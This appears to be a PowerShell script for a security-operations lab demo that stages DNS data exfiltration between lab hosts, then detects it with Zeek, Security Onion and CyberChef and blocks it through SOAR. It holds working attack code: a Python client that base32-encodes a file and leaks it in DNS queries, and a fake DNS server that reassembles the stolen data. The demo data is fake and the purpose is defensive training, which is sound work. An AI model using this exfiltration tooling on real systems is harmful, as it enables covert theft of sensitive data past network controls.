# Chay: powershell -ExecutionPolicy Bypass -File .\run.ps1
. (Join-Path $PSScriptRoot "..\_lib\demo.ps1")

# May chu DNS gia tren Kali: tra loi moi truy van va ghep cac manh lai thanh file goc.
$SERVER = @'
mkdir -p /tmp/ucd && cd /tmp/ucd || exit 1
cat > server.py <<'PY'
import base64, socket, time
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("10.10.10.10", 53)); parts = {}
while True:
    q, who = s.recvfrom(512)
    labels, i = [], 12
    while i < len(q) and q[i]:
        labels.append(q[i + 1:i + 1 + q[i]].decode("ascii", "replace")); i += q[i] + 1
    s.sendto(q[:2] + b"\x81\x80\x00\x01\x00\x01\x00\x00\x00\x00" + q[12:i + 5] + b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04\x0a\x0a\x0a\x0a", who)
    if len(labels) == 4 and labels[0][1:].isdigit():
        parts[int(labels[0][1:])] = labels[1].upper()
        data = "".join(parts[k] for k in sorted(parts)); data += "=" * (-len(data) % 8)
        try: open("stolen.txt", "wb").write(base64.b32decode(data))
        except Exception: pass
        print(time.strftime("%T"), who[0], ".".join(labels), flush=True)
PY
(sudo nohup python3 -I server.py > dns.log 2>&1 < /dev/null &); sleep 1; sudo ss -lun | grep 10.10.10.10:53
'@
$CLIENT = @'
mkdir -p /tmp/ucd && cd /tmp/ucd
cat > leak.py <<'PY'
import base64, os, socket, struct, sys, time
first, count, gap = int(sys.argv[1]), int(sys.argv[2]), float(sys.argv[3])
data = base64.b32encode(open("khach_hang.csv", "rb").read()).decode().rstrip("=").lower()
chunks = [data[i:i + 48] for i in range(0, len(data), 48)][first:first + count]
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2); got = 0
for n, c in enumerate(chunks, first):
    name = ["s%03d" % n, c, "cdn", "lab"]
    q = os.urandom(2) + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + b"".join(bytes([len(x)]) + x.encode() for x in name) + b"\0" + struct.pack("!HH", 1, 1)
    try: s.sendto(q, ("10.10.10.10", 53)); s.recvfrom(512); got += 1
    except OSError: pass
    time.sleep(gap)
print("gui %d truy van, nhan %d tra loi" % (len(chunks), got)); sys.exit(0 if got else 1)
PY
python3 -I - <<'PY'
rows = ["ma_kh,ho_ten,so_the(gia)"] + ["KH%03d,Khach Hang Demo %d,4000-0000-0000-%04d" % (i, i, i) for i in range(1, 21)]
open("khach_hang.csv", "w").write("\n".join(rows) + "\n")
PY
cat khach_hang.csv; wc -c khach_hang.csv
'@
$LEAK = @{
    Name = "VIC gui du lieu qua DNS"; Target = "lab-ubuntu22"
    Cmd = "cd /tmp/ucd && python3 -I leak.py 0 3 0"
}
$script:FlowText = 'Mang -> Zeek dns.log -> bo do ten mien dai -> SOAR -> AI -> Telegram -> iptables hai chieu'
$script:Closing = @(
    "Du lieu bi giau trong ten mien, noi ma tuong lua thuong bo qua. CyberChef giup doc lai noi dung that.",
    "Diem ky thuat dang chu y: phai chan ca chieu RA. Con so tren may Kali khong tang chung minh dieu do."
)
Start-Demo $PSScriptRoot "UC5 - TUON DU LIEU QUA DNS: giai ma bang CyberChef, chan ca HAI CHIEU" @(
    "Kich ban: ma doc tren VIC cat file khach hang thanh manh, ma hoa base32 roi giau vao ten mien.",
    "DNS thuong khong bi kiem soat nen du lieu di ra ma khong ai de y (MITRE T1048.003).",
    "Chi chan chieu VAO la khong du: truy van DNS van mang du lieu RA. SOAR phai chan ca hai chieu."
) "PCY-CONTAIN-DNS-EXFIL" $true {
    Step "Ke tan cong dung may chu DNS gia tren Kali"
    Run "lab-kali" "May chu nay tra loi moi truy van va ghep cac manh thanh file goc" $SERVER

    Step "Du lieu nhay cam tren VIC (so the la so gia)"
    Run "lab-ubuntu22" "Tao file khach hang gia va cong cu tuon du lieu" $CLIENT

    Step "TRUOC KHI CHAN: gui duoc du lieu qua DNS"
    Explain @(
        "Moi truy van trong nhu hoi dia chi mot trang web. That ra phan dau cua ten mien la du lieu bi danh cap."
    )
    Prove "TRUOC KHI CHAN" "LIEN LAC DUOC" $LEAK
    Run "lab-ubuntu22" "Tuon ca file: moi truy van mang 48 ky tu, bat dau dung dau phut, mat khoang 45 giay" "sleep `$(( (62 - 10#`$(date +%S)) % 60 )); cd /tmp/ucd && python3 -I leak.py 0 100 1.2"

    Step "Ke tan cong da co du lieu"
    Explain @(
        "Day la hau qua neu khong ai phat hien: ke tan cong ghep lai duoc nguyen ven danh sach khach hang."
    )
    Run "lab-kali" "Ten mien nhan duoc, va file da ghep lai" "cd /tmp/ucd; cat dns.log; echo '--- stolen.txt ---'; cat stolen.txt; wc -l dns.log"

    Step "Dieu tra tren Security Onion"
    Open-Hunt "destination.ip:10.10.10.10 AND destination.port:53" @("Chon mot dong DNS: ten mien dai bat thuong, dang sNNN.<ma hoa>.cdn.lab", "Phan <ma hoa> chinh la du lieu bi tuon.")
    $enc = Get-Lab "lab-ubuntu22" "python3 -I -c 'import base64;print(base64.b32encode(open(`"/tmp/ucd/khach_hang.csv`",`"rb`").read()).decode()[:192])'"
    if ($enc -match '^[A-Z2-7]+$') {
        $in = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($enc)).TrimEnd('=')
        Open-Page "$SOC/cyberchef/#recipe=From_Base32('A-Z2-7%3D',true)&input=$in" @("CyberChef co san trong Security Onion.", "INPUT la 4 manh dau ghep lai, OUTPUT hien ra thong tin khach hang.")
    }

    Wait-Proposal "6-8"
    Show-Zeek "dns" "Zeek dns.log: tung ten mien VIC da hoi" '."id.resp_h" == "10.10.10.10" and ."id.resp_p" == 53' '."id.orig_h", "->", ."id.resp_h", .query'
    Wait-Decision
    Step "SAU KHI CHAN: chay lai DUNG lenh do"
    Talk-Blocked
    Show-Rules
    Run "lab-kali" "So truy van Kali da nhan truoc khi thu lai" "wc -l < /tmp/ucd/dns.log | tee /tmp/ucd/truoc"
    Prove "SAU KHI CHAN" "BI CHAN" $LEAK
    Show-Counters
    Write-Host "`n  # Dem lai sau khi VIC co gui them: so dong co tang khong?" -ForegroundColor DarkCyan
    Show-Cmd "lab-kali" "cat /tmp/ucd/truoc; wc -l < /tmp/ucd/dns.log"
    $n = (Get-Lab "lab-kali" "cat /tmp/ucd/truoc; wc -l < /tmp/ucd/dns.log") -split "\s+"
    Write-Host "  truoc: $($n[0]), sau: $($n[1])" -ForegroundColor White
    if ($n.Count -eq 2 -and $n[0] -match '^[1-9]' -and $n[0] -eq $n[1]) { Write-Host "  => KHONG LOT RA GOI NAO" -ForegroundColor Green }
    else { Write-Host "  => CHUA CHUNG MINH DUOC (so khong khop hoac khong doc duoc)" -ForegroundColor Red; $script:Bad = $true }
    Prove "SAU KHI CHAN" "LIEN LAC DUOC" $OTHER

    Wait-Rollback
    Prove "SAU KHI GO" "LIEN LAC DUOC" $LEAK
} {
    Run "lab-kali" "Don dep: tat dich vu gia lap, xoa file tam" "sudo pkill -f '[s]erver.py'; sudo rm -rf /tmp/ucd; echo 'Kali da sach'"
    Run "lab-ubuntu22" "Don dep: tat dich vu gia lap, xoa file tam" "rm -rf /tmp/ucd; echo 'VIC da sach'"
}
